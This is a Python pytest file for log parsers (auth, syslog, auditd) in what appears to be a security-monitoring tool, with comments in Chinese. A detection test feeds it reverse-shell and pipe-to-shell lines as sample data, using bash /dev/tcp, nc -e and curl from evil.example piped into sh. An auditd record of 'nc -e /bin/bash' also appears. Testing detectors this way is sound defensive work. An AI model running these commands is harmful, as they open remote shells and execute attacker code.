"""解析器单元测试：``auth`` / ``syslog`` / ``auditd`` 与 ``ParserRegistry``。

覆盖契约见 ``docs/plan-phase2.md`` 第 1 节：时间戳归一化（RFC3164 双空格、ISO8601 转
UTC）、认证事件动词映射、sudo/su 提权元数据、cron/设备/反弹 shell 特征、auditd 多行
serial 聚合与 hex 解码，以及注册表自动识别与异常口径。
"""

from __future__ import annotations

from datetime import datetime, timezone

import pytest

from app.domain.models import ActionType, OutcomeType, Platform, ResourceType, RiskDomain, SourceType
from app.parsers.android_logcat import AndroidLogcatParser
from app.parsers.auditd import AuditdParser
from app.parsers.auth import AuthLogParser
from app.parsers.base import ParseContext
from app.parsers.registry import ParserRegistry, create_default_registry
from app.parsers.syslog import SyslogParser


@pytest.fixture()
def ctx() -> ParseContext:
    return ParseContext(batch_id="batch_parsers")


def only(events: list) -> object:
    assert len(events) == 1, f"期望恰好 1 个事件，实际 {len(events)}: {[getattr(e, 'raw_log', e) for e in events]}"
    return events[0]


# ---------------------------------------------------------------------------
# AuthLogParser
# ---------------------------------------------------------------------------


class TestAuthTimestamps:
    def test_rfc3164_double_space_day(self, ctx):
        # RFC3164 日期段单位数日补双空格：`Dec  1`，年份取 context.default_year
        line = "Dec  1 02:14:03 host sshd[1]: Failed password for root from 10.0.0.9 port 22 ssh2"
        event = only(AuthLogParser().parse_lines([line], ctx))
        assert event.timestamp == datetime(2026, 12, 1, 2, 14, 3, tzinfo=timezone.utc)
        assert event.host == "host"

    def test_iso8601_converted_to_utc(self, ctx):
        parser = AuthLogParser()
        east = only(parser.parse_lines(["2026-06-28T10:14:03+08:00 sshd[7]: Failed password for u from 1.2.3.4 port 22 ssh2"], ctx))
        zulu = only(parser.parse_lines(["2026-06-28T02:14:03Z sshd[7]: Failed password for u from 1.2.3.4 port 22 ssh2"], ctx))
        assert east.timestamp.tzinfo == timezone.utc
        assert east.timestamp == datetime(2026, 6, 28, 2, 14, 3, tzinfo=timezone.utc)
        assert zulu.timestamp == east.timestamp


class TestAuthEvents:
    def test_failed_password(self, ctx):
        line = "Jun 28 02:14:03 host sshd[44]: Failed password for bob from 203.0.113.7 port 55234 ssh2"
        event = only(AuthLogParser().parse_lines([line], ctx))
        assert event.action is ActionType.auth_failed
        assert event.outcome is OutcomeType.failure
        assert event.risk_domain is RiskDomain.security
        assert event.actor_user == "bob"
        assert event.source_ip == "203.0.113.7"
        assert event.resource_type is ResourceType.account
        assert event.metadata["auth_method"] == "password"
        assert event.metadata["port"] == 55234

    def test_invalid_user_failed_password(self, ctx):
        line = "Jun 28 02:14:05 host sshd[45]: Failed password for invalid user admin from 203.0.113.7 port 55235 ssh2"
        event = only(AuthLogParser().parse_lines([line], ctx))
        assert event.action is ActionType.auth_failed
        assert event.actor_user == "admin"
        assert event.source_ip == "203.0.113.7"

    def test_accepted_password_and_publickey(self, ctx):
        parser = AuthLogParser()
        password = only(parser.parse_lines(
            ["Jun 28 02:15:00 host sshd[51]: Accepted password for alice from 198.51.100.2 port 40022 ssh2"], ctx))
        key = only(parser.parse_lines(
            ["Jun 28 02:15:02 host sshd[52]: Accepted publickey for dave from 198.51.100.3 port 40023 ssh2"], ctx))
        assert password.action is ActionType.auth_success
        assert password.outcome is OutcomeType.success
        assert password.metadata["auth_method"] == "password"
        assert key.actor_user == "dave"
        assert key.metadata["auth_method"] == "publickey"

    def test_sudo_command_metadata(self, ctx):
        line = ("Jun 28 03:00:00 host sudo: alice : TTY=pts/0 ; PWD=/home/alice ; "
                "USER=root ; COMMAND=/usr/bin/apt update")
        event = only(AuthLogParser().parse_lines([line], ctx))
        assert event.action is ActionType.privilege_escalation
        assert event.outcome is OutcomeType.success
        assert event.actor_user == "alice"
        assert event.actor_process == "sudo"
        assert event.resource_target == "/usr/bin/apt update"
        assert event.metadata == {
            "tty": "pts/0",
            "pwd": "/home/alice",
            "target_user": "root",
            "command": "/usr/bin/apt update",
        }

    def test_su_session_actor_from_by(self, ctx):
        # `by` 后的用户名是真正的发起者，不能被 uid=0（目标账户）反查覆盖
        line = ("Jun 28 03:05:00 host su[900]: pam_unix(su:session): session opened "
                "for user root(uid=0) by bob(uid=1003)")
        event = only(AuthLogParser().parse_lines([line], ctx))
        assert event.action is ActionType.privilege_escalation
        assert event.actor_user == "bob"
        assert event.resource_target == "root"
        assert event.actor_pid == 900

    def test_useradd_and_usermod(self, ctx):
        parser = AuthLogParser()
        add = only(parser.parse_lines(
            ["Jun 28 04:00:00 host useradd[120]: new user: name=eve, UID=1005, GID=1005, home=/home/eve"], ctx))
        mod = only(parser.parse_lines(
            ["Jun 28 04:01:00 host usermod[121]: change user 'bob' shell to '/bin/zsh'"], ctx))
        assert add.action is ActionType.account_change
        assert add.outcome is OutcomeType.success
        assert add.actor_process == "useradd"
        assert add.resource_target == "eve"
        assert mod.action is ActionType.account_change
        assert mod.actor_process == "usermod"
        assert mod.resource_target == "bob"

    def test_blank_and_malformed_lines_tolerated(self, ctx):
        parser = AuthLogParser()
        lines = [
            "",
            "   ",
            "this is not a syslog line at all",
            "Jun 28 05:00:00 host sshd[1]: Connection closed by authenticating user root 203.0.113.9 port 22 [preauth]",
        ]
        events = parser.parse_lines(lines, ctx)
        # 空行与无时间戳乱码跳过；带时间戳的普通 sshd 行降级为中性 system_event
        event = only(events)
        assert event.action is ActionType.system_event
        assert event.risk_domain is RiskDomain.neutral
        assert event.line_number == 4


# ---------------------------------------------------------------------------
# SyslogParser
# ---------------------------------------------------------------------------


class TestSyslogParser:
    def test_cron_cmd_trigger(self, ctx):
        line = "Jun 28 02:30:00 host CRON[301]: (root) CMD (/usr/local/bin/nightly-backup.sh)"
        event = only(SyslogParser().parse_lines([line], ctx))
        assert event.action is ActionType.process_exec
        assert event.risk_domain is RiskDomain.neutral
        assert event.actor_user == "root"
        assert event.actor_process == "CRON"
        assert event.resource_target == "/usr/local/bin/nightly-backup.sh"
        assert event.metadata["trigger"] == "cron"
        assert event.metadata["command"] == "/usr/local/bin/nightly-backup.sh"

    def test_camera_device_access_privacy(self, ctx):
        line = "Jun 28 02:31:00 host kernel: media-syncd opened /dev/video0 for capture"
        event = only(SyslogParser().parse_lines([line], ctx))
        assert event.action is ActionType.device_access
        assert event.risk_domain is RiskDomain.privacy
        assert event.resource_type is ResourceType.device
        assert event.resource_target == "/dev/video0"

    @pytest.mark.parametrize("message", [
        "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1",
        "nc -e /bin/bash 203.0.113.5 4444",
        "exec 5<>/dev/tcp/198.51.100.9/9001",
        "curl http://evil.example/payload.sh | sh",
    ])
    def test_reverse_shell_signatures(self, ctx, message):
        line = f"Jun 28 02:32:00 host bash[777]: {message}"
        event = only(SyslogParser().parse_lines([line], ctx))
        assert event.action is ActionType.process_exec
        assert event.risk_domain is RiskDomain.security
        assert event.resource_type is ResourceType.process

    def test_plain_line_system_event(self, ctx):
        line = "Jun 28 02:33:00 host systemd[1]: Started Daily apt download activities."
        event = only(SyslogParser().parse_lines([line], ctx))
        assert event.action is ActionType.system_event
        assert event.outcome is OutcomeType.unknown
        assert event.risk_domain is RiskDomain.neutral
        assert event.actor_process == "systemd"


# ---------------------------------------------------------------------------
# AuditdParser
# ---------------------------------------------------------------------------

SYSCALL_OPEN_TMPL = (
    'type=SYSCALL msg=audit({stamp}:{serial}): arch=c000003e syscall=257 success=yes exit=3 '
    'auid={auid} uid={uid} gid=0 pid={pid} comm="{comm}" exe="/usr/bin/cat" key="files"'
)


def audit_group(path: str, *, stamp: str = "1750000000.123", serial: str = "456",
                auid: str = "4294967295", uid: str = "0", pid: str = "812",
                comm: str = "cat", cwd_hex: str | None = None) -> list[str]:
    """构造一组共享 serial 的 SYSCALL+CWD+PATH+PROCTITLE 记录。"""
    proctitle_hex = bytes(f"cat {path}\x00".encode()).hex()
    cwd = cwd_hex or path.encode().hex()
    return [
        SYSCALL_OPEN_TMPL.format(stamp=stamp, serial=serial, auid=auid, uid=uid, pid=pid, comm=comm),
        f'type=CWD msg=audit({stamp}:{serial}): cwd="{cwd}"',
        f'type=PATH msg=audit({stamp}:{serial}): item=0 name="{path.encode().hex()}" nametype=NORMAL dev=08:01 inode=132',
        f"type=PROCTITLE msg=audit({stamp}:{serial}): proctitle={proctitle_hex}",
    ]


class TestAuditdParser:
    def test_multiline_serial_aggregation(self, ctx):
        lines = audit_group("/etc/passwd")
        event = only(AuditdParser().parse_lines(lines, ctx))
        # 4 行聚合成 1 个事件，raw_log 保留全部原始行，line_number 指向组首
        assert event.line_number == 1
        assert event.raw_log.splitlines() == lines
        assert event.metadata["serial"] == "456"
        assert event.metadata["syscall"] == "257"
        assert event.host == ctx.default_host
        # epoch 1750000000.123 → 2025-06-15 15:06:40.123 UTC
        assert event.timestamp == datetime(2025, 6, 15, 15, 6, 40, 123000, tzinfo=timezone.utc)

    def test_hex_proctitle_decoded(self, ctx):
        lines = audit_group("/etc/passwd")
        event = only(AuditdParser().parse_lines(lines, ctx))
        assert event.metadata["proctitle"] == "cat /etc/passwd"
        assert event.metadata["cwd"] == "/etc/passwd"

    def test_auid_unset_falls_back_to_uid(self, ctx):
        lines = audit_group("/etc/passwd", auid="4294967295", uid="1001")
        event = only(AuditdParser().parse_lines(lines, ctx))
        assert event.actor_user == "bob"  # auid 哨兵值无效，回退 uid=1001 → bob

    def test_auid_resolved_via_uid_map(self, ctx):
        lines = audit_group("/etc/passwd", auid="1000", uid="0")
        event = only(AuditdParser().parse_lines(lines, ctx))
        assert event.actor_user == "alice"

    def test_dev_path_device_access(self, ctx):
        lines = audit_group("/dev/video0")
        event = only(AuditdParser().parse_lines(lines, ctx))
        assert event.action is ActionType.device_access
        assert event.resource_type is ResourceType.device
        assert event.risk_domain is RiskDomain.privacy
        assert event.resource_target == "/dev/video0"

    def test_ssh_private_key_file_read_privacy(self, ctx):
        lines = audit_group("/home/alice/.ssh/id_rsa")
        event = only(AuditdParser().parse_lines(lines, ctx))
        assert event.action is ActionType.file_read
        assert event.resource_type is ResourceType.file
        assert event.risk_domain is RiskDomain.privacy

    def test_ssh_host_key_neutral(self, ctx):
        # /etc/ssh/ssh_host_rsa_key 是高敏但非隐私域：不得命中 `.ssh/id_` 标记
        lines = audit_group("/etc/ssh/ssh_host_rsa_key")
        event = only(AuditdParser().parse_lines(lines, ctx))
        assert event.action is ActionType.file_read
        assert event.risk_domain is RiskDomain.neutral

    def test_execve_process_exec(self, ctx):
        lines = [
            'type=SYSCALL msg=audit(1750000001.500:457): arch=c000003e syscall=59 success=yes '
            'exit=0 ppid=1 pid=900 auid=1000 uid=1000 comm="nc" exe="/usr/bin/nc"',
            'type=CWD msg=audit(1750000001.500:457): cwd="/tmp"',
            'type=EXECVE msg=audit(1750000001.500:457): argc=4 a0="nc" a1="-e" a2="/bin/bash" a3="10.0.0.1 4444"',
        ]
        event = only(AuditdParser().parse_lines(lines, ctx))
        assert event.action is ActionType.process_exec
        assert event.resource_type is ResourceType.process
        assert event.risk_domain is RiskDomain.neutral
        assert event.resource_target == "/usr/bin/nc"  # 无 PATH 记录时回退 exe
        assert event.actor_user == "alice"

    def test_outcome_failure_and_malformed_lines(self, ctx):
        lines = [
            "garbage without audit id",
            'type=SYSCALL msg=audit(1750000002.000:458): syscall=257 success=no auid=1002 uid=1002 pid=950 comm="cat" exe="/usr/bin/cat"',
            "",
            'type=PATH msg=audit(1750000002.000:458): item=0 name="/etc/shadow" nametype=NORMAL',
            "totally unrelated text",
        ]
        event = only(AuditdParser().parse_lines(lines, ctx))
        assert event.outcome is OutcomeType.failure
        assert event.actor_user == "dave"
        assert event.resource_target == "/etc/shadow"
        assert event.risk_domain is RiskDomain.privacy
        assert event.line_number == 2

    def test_two_serials_split_into_two_events(self, ctx):
        lines = audit_group("/etc/passwd", serial="456") + audit_group("/var/log/auth.log", serial="457")
        events = AuditdParser().parse_lines(lines, ctx)
        assert len(events) == 2
        assert [e.metadata["serial"] for e in events] == ["456", "457"]


# ---------------------------------------------------------------------------
# ParserRegistry
# ---------------------------------------------------------------------------


AUTH_SAMPLE = ["Jun 28 02:14:03 host sshd[44]: Failed password for bob from 203.0.113.7 port 55234 ssh2"]
SYSLOG_SAMPLE = ["Jun 28 02:30:00 host CRON[301]: (root) CMD (/usr/local/bin/nightly-backup.sh)"]
AUDITD_SAMPLE = ['type=SYSCALL msg=audit(1750000000.123:456): syscall=257 success=yes auid=1000 uid=0 pid=1 comm="cat"']
LOGCAT_SAMPLE = ["12-01 03:05:11.120  1234  1300 I AppOps : startOperation: permission=CAMERA package=com.x uid=10123"]


class TestParserRegistry:
    def test_detect_and_get_four_sources(self):
        registry = create_default_registry()
        assert isinstance(registry.detect_and_get(AUTH_SAMPLE), AuthLogParser)
        assert isinstance(registry.detect_and_get(SYSLOG_SAMPLE), SyslogParser)
        assert isinstance(registry.detect_and_get(AUDITD_SAMPLE), AuditdParser)
        assert isinstance(registry.detect_and_get(LOGCAT_SAMPLE), AndroidLogcatParser)

    def test_unknown_source_type_raises_key_error(self):
        registry = create_default_registry()
        with pytest.raises(KeyError):
            registry.get("windows_evtx")

    def test_meaningless_text_raises_value_error(self):
        registry = create_default_registry()
        with pytest.raises(ValueError):
            registry.detect_and_get(["hello world", "lorem ipsum dolor sit amet", ""])

    def test_list_capabilities(self):
        caps = create_default_registry().list_capabilities()
        assert len(caps) == 4
        by_class = {cap["parser_class"]: cap for cap in caps}
        assert set(by_class) == {"AuthLogParser", "SyslogParser", "AuditdParser", "AndroidLogcatParser"}
        assert by_class["AuthLogParser"]["source_type"] == SourceType.auth.value
        assert by_class["AuthLogParser"]["platform"] == Platform.linux.value
        assert by_class["AndroidLogcatParser"]["platform"] == Platform.android.value
